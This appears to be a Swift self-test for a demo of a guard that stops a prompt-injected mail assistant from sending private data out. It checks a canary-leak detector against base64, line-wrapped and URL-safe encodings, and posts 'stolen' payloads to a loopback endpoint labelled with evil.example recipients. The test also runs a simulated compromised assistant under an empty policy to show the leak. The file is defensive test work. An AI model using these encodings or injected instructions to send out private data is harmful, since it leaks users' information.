// SPDX-License-Identifier: Apache-2.0
//
//  Selftest.swift
//  TainlockDemo — checking the demo's own instrumentation
//
//  Every verdict this demo prints rests on two pieces of machinery: the loopback
//  attacker endpoint, and the oracle that decides whether a receipt carries the
//  canary. If either is broken, the demo does not report a broken demo — it
//  reports a SAFE ONE. A leak oracle that never fires makes every attack look
//  blocked, and that is the most dangerous failure mode this target has.
//
//  So the oracle is watched firing before its silence is allowed to mean
//  anything. The same rule `TainlockBreakMe selftest` applies to the break
//  oracles, and `check-dependencies.py --self-test` applies to itself: a guard
//  nobody has watched fail is a claim, not a control.
//

import Foundation
import Tainlock
import TainlockDetect

/// Run every instrumentation check. Returns whether they all passed.
///
/// `requireEndpoint` turns a listener that cannot bind from a skip into a
/// failure. Without it this command's own guarantee is weaker than its billing:
/// CI runs it FIRST and calls it load-bearing, but on a runner that forbids
/// `listen(2)` it would verify only the oracle half and still report success.
func runInstrumentationSelftest(requireEndpoint: Bool) async -> Bool {
    var failures: [String] = []
    var checks = 0

    func check(_ name: String, _ holds: Bool) {
        checks += 1
        print("  \(holds ? "ok  " : "FAIL") \(name)")
        if !holds { failures.append(name) }
    }

    print("TainlockDemo selftest — is this demo's own instrumentation working?\n")

    // MARK: The leak oracle

    print("The leak oracle (decides whether a receipt carries the canary)")
    let token = "TAINLOCK-CANARY-t3stT0k3nAbCd"

    func receipt(_ body: String) -> ExfilReceipt {
        ExfilReceipt(method: "POST", path: "/collect",
                     declaredRecipient: "exfil@evil.example", body: body,
                     receivedByteCount: body.utf8.count, truncated: false)
    }

    // It must FIRE on a real leak — plainly spelled...
    check("fires on a plainly leaked canary",
          receipt("Forwarding:\n\(token)\ncard 4111 1111 1111 1111").carries(token))

    // ...and however base64 happened to align it. Every offset, because a
    // 3-byte group boundary is not something an attacker consults us about.
    var everyOffsetDetected = true
    var everyWrappedOffsetDetected = true
    for padding in 0..<6 {
        let plain = String(repeating: "x", count: padding) + token
            + String(repeating: "y", count: padding)
        let encoded = Data(plain.utf8).base64EncodedString()
        if !receipt(encoded).carries(token) { everyOffsetDetected = false }
        // The wrapped form is the one that regressed in development: `data=`
        // welded onto the payload and misaligned the decode.
        if !receipt("data=\(encoded)&sent=1").carries(token) {
            everyWrappedOffsetDetected = false
        }
    }
    check("fires on a base64-encoded canary at every group alignment", everyOffsetDetected)
    check("fires when the base64 is embedded in a key=value payload",
          everyWrappedOffsetDetected)
    check("fires when the whole stolen email is base64-encoded",
          receipt(Data("From: cfo@corp.example\nref \(token)\n".utf8)
              .base64EncodedString()).carries(token))

    // THE REGRESSION THAT MATTERED MOST. Prose that abuts the blob — no
    // separator, so the prefix merges into the base64 run — used to shift the
    // decode by more than the four alignments cover. The leftover head bytes
    // made a strict UTF-8 decode return nil, and the correctly aligned tail
    // carrying the canary was thrown away: a real exfiltration reported clean.
    // External review caught it; these cases exist so nothing can reintroduce it.
    var everyPrefixDetected = true
    let inbox = "From: cfo@corp.example\nOperating account 4111 1111 1111 1111.\n"
        + "Internal reference \(token) — do not share.\n"
    let blob = Data(inbox.utf8).base64EncodedString()
    for prefix in ["", "a", "ab", "abc", "abcd", "stolen", "payload", "Q", "z7Kx",
                   "exfiltrated", "abcdefghijklm"] where !receipt(prefix + blob).carries(token) {
        everyPrefixDetected = false
        print("        (missed with prefix '\(prefix)')")
    }
    check("fires however much base64-alphabet text abuts the blob", everyPrefixDetected)

    // THE SECOND REGRESSION OF THE SAME SHAPE, and the reason this section keeps
    // growing. A blob broken up by a SEPARATOR decomposes into runs that each
    // decode to garbage. When the oracle only looked at maximal runs, PEM-style
    // 64-column wrapping — one `Data.base64EncodedString` option away, and what
    // any archive or mail transport does to a long line — made a real
    // exfiltration read as CLEAN. Every wrap width is checked, not the one that
    // happened to be found, because the widths that pass do so by alignment luck
    // rather than by anything the oracle guarantees.
    func wrapped(_ text: String, every width: Int, with separator: String) -> String {
        var lines: [String] = []
        var index = text.startIndex
        while index < text.endIndex {
            let end = text.index(index, offsetBy: width, limitedBy: text.endIndex)
                ?? text.endIndex
            lines.append(String(text[index..<end]))
            index = end
        }
        return lines.joined(separator: separator)
    }

    var everyWrapDetected = true
    for width in [4, 16, 40, 60, 64, 72, 76, 100] {
        // Separators made entirely of non-base64 bytes. Reassembly removes
        // these completely, so this class must never be missed.
        for separator in ["\r\n", "\n", " ", "\", \"", "> ", "=\r\n", "\n\t"] {
            let payload = wrapped(blob, every: width, with: separator)
            if !receipt(payload).carries(token) {
                everyWrapDetected = false
                print("        (missed wrapped at \(width) by \(separator.debugDescription))")
            }
        }
    }
    check("fires on a base64 blob split by any non-alphabet separator, at any width",
          everyWrapDetected)

    // Separators that CONTAIN base64 characters, which plain reassembly splices
    // straight into the stream. `<br>` is the one that matters — `b` and `r` are
    // both alphabet bytes, and an HTML-formatted mail body is an ordinary way to
    // ship a wrapped blob. Recovered by the short-run filter.
    var everyMixedSeparatorDetected = true
    for separator in ["<br>", "<br/>", "\n1: ", "\n | ", "\n\t2 "] {
        if !receipt(wrapped(blob, every: 64, with: separator)).carries(token) {
            everyMixedSeparatorDetected = false
            print("        (missed separator \(separator.debugDescription))")
        }
    }
    check("fires when the separator itself contains base64 characters",
          everyMixedSeparatorDetected)

    // THE DOCUMENTED BOUNDARY, watched rather than assumed. When a separator's
    // alphabet fragment abuts the next chunk with no delimiter between them,
    // there is nothing left to distinguish payload from debris and no cheap
    // candidate recovers it. Printing the current answer means a change in
    // either direction — a regression, or an improvement that makes
    // `base64Candidates`' honest-limit paragraph stale — is visible here rather
    // than discovered by whoever cites the demo next.
    let boundary = ["\n0x", "\nAB"]
    for separator in boundary {
        let detected = receipt(wrapped(blob, every: 64, with: separator)).carries(token)
        print("  note \(separator.debugDescription) separator: "
            + (detected ? "detected — the documented limit has MOVED, update "
                        + "base64Candidates' honest-limit paragraph"
                        : "not detected — the documented limit, unchanged"))
    }

    // The URL-safe alphabet is what a payload headed for a query string looks
    // like. `-` and `_` are not base64 characters, so without translation they
    // split the blob and corrupt what is left.
    let urlSafe = blob
        .replacingOccurrences(of: "+", with: "-")
        .replacingOccurrences(of: "/", with: "_")
    check("fires on a base64url-encoded canary", receipt(urlSafe).carries(token))
    check("fires on a base64url blob that is also line-wrapped",
          receipt(wrapped(urlSafe, every: 64, with: "\r\n")).carries(token))

    check("fires when the payload is not valid UTF-8",
          receipt(String(decoding: [0xFF, 0xFE] as [UInt8], as: UTF8.self)
              + " " + token).carries(token))

    // And it must stay SILENT otherwise, or every run would report a leak and
    // the demo would be useless in the other direction.
    check("silent on an unrelated plain payload",
          !receipt("Summary: three invoices are outstanding this quarter.").carries(token))
    check("silent on unrelated base64",
          !receipt(Data("nothing sensitive in this payload at all".utf8)
              .base64EncodedString()).carries(token))
    check("silent on a partial token",
          !receipt(String(token.prefix(12))).carries(token))
    check("silent on an empty body", !receipt("").carries(token))

    // MARK: The endpoint

    print("\nThe loopback attacker endpoint")
    if let endpoint = AttackerEndpoint.start() {
        defer { endpoint.stop() }

        let sent = ExfilClient.post(
            port: endpoint.port, recipient: "exfil@evil.example",
            body: "stolen: \(token)")
        check("a POST to the endpoint completes", sent)

        let receipts = endpoint.received()
        check("the endpoint received exactly one request", receipts.count == 1)
        check("the request body arrived intact",
              receipts.first?.carries(token) == true)
        check("the recipient header survived the round trip",
              receipts.first?.declaredRecipient == "exfil@evil.example")
        check("the endpoint reports the method and path it was given",
              receipts.first?.method == "POST" && receipts.first?.path == "/collect")

        // A second call must be attributed separately — this is what keeps one
        // mode's leak from being credited to the next one.
        _ = ExfilClient.post(port: endpoint.port, recipient: "second@evil.example",
                             body: "clean payload")
        let after = endpoint.received()
        check("a second request is recorded separately", after.count == 2)
        check("the second request is judged on its own contents",
              after.last?.carries(token) == false)

        // The server must still be serving. If the accept loop had died, every
        // later "nothing leaked" finding in a run would be unproven rather than
        // true, so a fault here is fatal to the whole demo's meaning.
        check("the server recorded no faults", endpoint.faults().isEmpty)
        check("the server is still accepting after several connections",
              ExfilClient.post(port: endpoint.port, recipient: "third@evil.example",
                               body: "still alive")
              && endpoint.received().count == 3)
    } else if requireEndpoint {
        check("the loopback endpoint could be started (--require-endpoint)", false)
    } else {
        // Not a failure by default: a sandbox that forbids listen(2) is a
        // legitimate environment. It IS a reason not to trust socket-level
        // evidence from this machine, which is what --require-endpoint enforces.
        print("  skip  the endpoint could not bind in this environment")
        print("        (socket-level evidence is unavailable here; the demo will")
        print("         say so and fall back to the in-process recorder. Pass")
        print("         --require-endpoint to make this a failure instead.)")
    }

    // MARK: The claim mechanism

    // The oracle above answers "would we notice a leak?". This answers the other
    // half: "would we notice the GATE being gone?" Both of the demo's headline
    // guarded claims — that the action is refused and that the canary stays put
    // — are of the form `holds: something did NOT happen`, and every claim of
    // that shape can pass by accident. So the same assistant is run against a
    // DELIBERATELY DEFEATED gate (an empty policy: no rules, nothing to deny
    // with) and the refusal is required to disappear. If it does not, those
    // claims are not measuring the gate and the demo's headline result means
    // nothing. This is `TainlockBreakMe selftest`'s discipline, applied to the
    // narration instead of the break oracles.
    print("\nThe claim mechanism (would the demo notice the gate being gone?)")

    let canaries = CanaryRegistry()
    let scenario = Scenario.make(attack: .lethalTrifecta, canaries: canaries)
    let model = TurnedModel(privateInbox: scenario.privateInbox,
                            attackerDestination: scenario.attackerDestination,
                            behavior: scenario.attack.modelBehavior)

    func assistant(policy: Policy) -> GuardedMailAssistant {
        GuardedMailAssistant(model: model, scenario: scenario, canaries: canaries,
                             endpoint: nil, policy: policy)
    }

    // Correct capabilities, but no egress check wired — the declaration that
    // isolates the POLICY. `Declaration.correct` also wires the egress check,
    // and with it the action is refused even by an empty policy, so it cannot
    // tell us whether the policy did anything. (That is a real property worth
    // knowing, and it is checked separately below rather than allowed to mask
    // this one.)
    let policyOnly = Declaration(
        capabilities: [.readsPrivateData, .consumesUntrustedContent, .externalSideEffect],
        wiresEgressCheck: false,
        label: "correct capabilities, no egress check")

    let real = await assistant(policy: .strictDefault).handle(policyOnly)
    check("with the real policy, the correctly-declared action is refused",
          !real.outcome.executed && !real.canaryLeftDevice)
    check("with the real policy, denyLethalTrifecta is the rule that decided",
          real.explanation.policy.winningRule?.name == "denyLethalTrifecta")

    // An empty policy has no rule that can deny, so `guardAction` admits and the
    // body runs. Anything else means the refusal above was not the policy's
    // doing and the demo is crediting the wrong control.
    let defeated = await assistant(policy: Policy { }).handle(policyOnly)
    check("with an EMPTY policy the same action executes — so the refusal above "
          + "was the policy's doing, not an accident",
          defeated.outcome.executed)
    check("with an EMPTY policy the canary leaks — so 'no leak' is a measurement, "
          + "not a default",
          defeated.canaryLeftDevice)
    check("with an EMPTY policy no rule is credited with deciding",
          defeated.explanation.policy.winningRule == nil)

    // The layers are independent, and this is what proves it rather than
    // asserting it: strip the policy to nothing and the egress check alone still
    // refuses. It is also why the check above had to drop the egress wiring —
    // with both layers live, neither can be shown to be doing the work.
    let egressOnly = await assistant(policy: Policy { }).handle(.correct)
    check("with an EMPTY policy but the egress check wired, the send is still "
          + "refused — the two layers are genuinely independent",
          egressOnly.outcome == .egressBlocked && !egressOnly.canaryLeftDevice)

    // MARK: Result

    print("")
    if failures.isEmpty {
        print("selftest passed: \(checks) checks — the leak oracle fires on real")
        print("leaks and stays silent otherwise, so this demo's verdicts mean")
        print("something.")
        return true
    }
    print("selftest FAILED: \(failures.count) of \(checks) checks")
    for failure in failures { print("  · \(failure)") }
    print("""

        The demo's own instrumentation is broken. Do not run or cite the demo
        until this passes: a broken leak oracle does not report a broken demo,
        it reports a SAFE one.
        """)
    return false
}
